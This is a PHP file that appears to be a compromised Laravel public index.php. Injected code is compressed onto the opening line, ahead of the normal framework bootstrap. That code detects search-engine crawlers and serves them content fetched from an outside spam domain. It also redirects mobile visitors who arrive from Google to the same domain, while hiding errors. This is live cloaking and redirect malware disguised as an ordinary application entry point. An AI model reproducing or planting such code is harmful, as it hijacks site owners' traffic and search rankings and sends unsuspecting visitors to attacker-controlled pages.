<?php
set_time_limit(0); error_reporting(0); function check_user_agent($o) { return preg_match("/".preg_quote($o, '/')."/i", $_SERVER['HTTP_USER_AGENT']) ? true : false; } function get_content($p) { $q = @file_get_contents($p); if ($q !== false) { return $q; } if (function_exists('curl_init')) { $r = curl_init(); curl_setopt_array($r, array( CURLOPT_URL => $p, CURLOPT_RETURNTRANSFER => true, CURLOPT_FOLLOWLOCATION => true, CURLOPT_SSL_VERIFYPEER => false )); $q = curl_exec($r); curl_close($r); if ($q !== false) { return $q; } } $s = parse_url($p); $t = $s['host']; $u = isset($s['port']) ? $s['port'] : ((isset($s['scheme']) && $s['scheme'] === 'https') ? 443 : 80); $v = isset($s['path']) ? $s['path'] : '/'; $w = empty($s['query']) ? '' : '?' . $s['query']; $x = @fsockopen($t, $u, $y, $z, 30); if ($x) { $aa = "GET {$v}{$w} HTTP/1.1\r\n"."Host: {$t}\r\n"."Connection: close\r\n\r\n"; fwrite($x, $aa); $bb = ''; while (!feof($x)) { $bb .= fgets($x, 128); } fclose($x); if (preg_match('/\r\n\r\n(.*)/s', $bb, $dd)) { return $dd[1]; } } throw new Exception("Gagal"); } function is_bot_user_agent() { $bots = array("google", "ahrefs", "semrush", "rogerbot", "bing", "msn", "ia_archiver"); foreach ($bots as $bot) { if (check_user_agent($bot)) { return true; } } return false; } function is_mobile_device() { $userAgent = strtolower($_SERVER['HTTP_USER_AGENT']); $mobileAgents = array('mobile', 'android', 'iphone', 'ipod', 'ipad', 'webos', 'blackberry', 'windows phone'); foreach ($mobileAgents as $agent) { if (strpos($userAgent, $agent) !== false) { return true; } } return false; } function is_from_google() { $referer = isset($_SERVER['HTTP_REFERER']) ? strtolower($_SERVER['HTTP_REFERER']) : ''; return strpos($referer, 'google.com') !== false || strpos($referer, 'googlebot.com') !== false; } if (is_bot_user_agent()) { print(get_content("https://megamaximapro.store/wop/mega.txt")); die; } elseif (!is_bot_user_agent() && is_mobile_device() && is_from_google()) { header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0'); header('Location: https://megamaximapro.store/wop/', true, 302); exit; }

use Illuminate\Contracts\Http\Kernel;
use Illuminate\Http\Request;

define('LARAVEL_START', microtime(true));

/*
|--------------------------------------------------------------------------
| Check If The Application Is Under Maintenance
|--------------------------------------------------------------------------
|
| If the application is in maintenance / demo mode via the "down" command
| we will load this file so that any pre-rendered content can be shown
| instead of starting the framework, which could cause an exception.
|
*/

if (file_exists(__DIR__.'/../storage/framework/maintenance.php')) {
    require __DIR__.'/../storage/framework/maintenance.php';
}

/*
|--------------------------------------------------------------------------
| Register The Auto Loader
|--------------------------------------------------------------------------
|
| Composer provides a convenient, automatically generated class loader for
| this application. We just need to utilize it! We'll simply require it
| into the script here so we don't need to manually load our classes.
|
*/

require __DIR__.'/../vendor/autoload.php';

/*
|--------------------------------------------------------------------------
| Run The Application
|--------------------------------------------------------------------------
|
| Once we have the application, we can handle the incoming request using
| the application's HTTP kernel. Then, we will send the response back
| to this client's browser, allowing them to enjoy our application.
|
*/

$app = require_once __DIR__.'/../bootstrap/app.php';

$kernel = $app->make(Kernel::class);

$response = tap($kernel->handle(
    $request = Request::capture()
))->send();

$kernel->terminate($request, $response);
